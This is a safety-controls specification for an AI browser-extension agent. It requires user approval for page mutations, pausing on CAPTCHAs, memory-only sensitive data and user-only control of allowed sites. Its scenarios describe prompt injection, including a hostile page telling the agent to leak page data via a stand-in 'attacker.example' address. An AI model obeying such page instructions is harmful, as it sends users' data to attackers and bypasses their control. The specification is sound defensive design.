# safety-controls Specification

## Purpose

Defines the channel-level safety rails enforced during the proof of concept: no page mutation (entry, selection, click or submit) runs without explicit user approval, execution pauses and hands control back to the user when a challenge is detected, sensitive values are kept in memory only, and an address the agent supplies cannot carry information to a site the user has not allowed.

## Requirements

### Requirement: Pause on challenge detection
The extension SHALL pause command execution and surface control back to the user when it detects a CAPTCHA, one-time-password prompt, or other human-verification challenge, resuming only after the user resolves it.

#### Scenario: Challenge detected mid-sequence
- **WHEN** a command execution encounters a CAPTCHA or OTP challenge on the page
- **THEN** execution halts, the user is notified to resolve the challenge, and no further commands run until the user signals readiness

#### Scenario: Resume after challenge
- **WHEN** the user confirms the challenge has been resolved
- **THEN** command execution may resume from the paused point

### Requirement: Sensitive values stay in memory only
The system SHALL keep sensitive field values (such as personal or financial data) in memory for the duration of the session only, and SHALL NOT persist them to disk or transmit them beyond what the specific command requires.

#### Scenario: Sensitive value not persisted
- **WHEN** a command writes or reads a sensitive field value
- **THEN** the value is held only in memory for the session and is not written to any persistent store

#### Scenario: Session end clears sensitive state
- **WHEN** the session ends or the extension disconnects
- **THEN** any in-memory sensitive values are discarded

### Requirement: No unapproved mutation
The system SHALL NOT execute any page mutation — form submission, text entry into a field, selection change, or activation of a link or button — without an explicit user approval decision delivered through the extension's approval flow. Because a link's effect cannot be reliably classified as navigation versus a server-side action, clicks are mutations for this purpose. Refusals and expiries of unapproved mutations SHALL be recorded in the audit log.

#### Scenario: Submit requires approval
- **WHEN** a submit action is proposed and the user accepts it in the extension popup
- **THEN** the submission executes and the decision and outcome are recorded in the audit log

#### Scenario: Unapproved mutation never executes
- **WHEN** a mutation proposal (entry, selection, click, or submit) is rejected or expires without a decision
- **THEN** no page modification occurs and the rejection or expiry is recorded in the audit log

#### Scenario: Direct dispatch of a mutation refused
- **WHEN** a direct (non-proposal) command attempting a page mutation is dispatched over the channel
- **THEN** the system refuses to execute it and records the refusal in the audit log

### Requirement: The agent cannot widen its own site access
Only the user, through the extension's own interface or by accepting a navigate proposal, SHALL be able to add a site to the sites allowed for the session. No command, proposal, or other message arriving from the server, and no content of a web page, SHALL add, remove or change allowed sites.

#### Scenario: Server messages cannot allow a site
- **WHEN** the server sends a command or proposal that carries an instruction to allow a site, or any other attempt to change the allowed set
- **THEN** the allowed set is unchanged and the navigation, if any, is refused as usual

#### Scenario: Page content cannot allow a site
- **WHEN** a page the agent is reading contains text or script that claims the user has allowed a site
- **THEN** the allowed set is unchanged

### Requirement: Page content cannot cause an outbound navigation without the user's permission
Whatever a page the agent reads says, an address the agent supplies SHALL be opened only if its site is the current site or one the user has allowed, so that information read from a page cannot be sent to another site through an address.

#### Scenario: Hostile page asks the agent to leak what it read
- **WHEN** a page tells the agent to open `https://attacker.example/?d=` followed by data from the page and the agent issues that navigate command
- **THEN** no request is made to `attacker.example` unless the user allows that site, and the user is shown a site access request instead

#### Scenario: Data in the address of an allowed site is not blocked by this rule
- **WHEN** a navigate command targets an address on the current site, including one with a query string
- **THEN** it proceeds, because that site already holds the information the user chose to use there
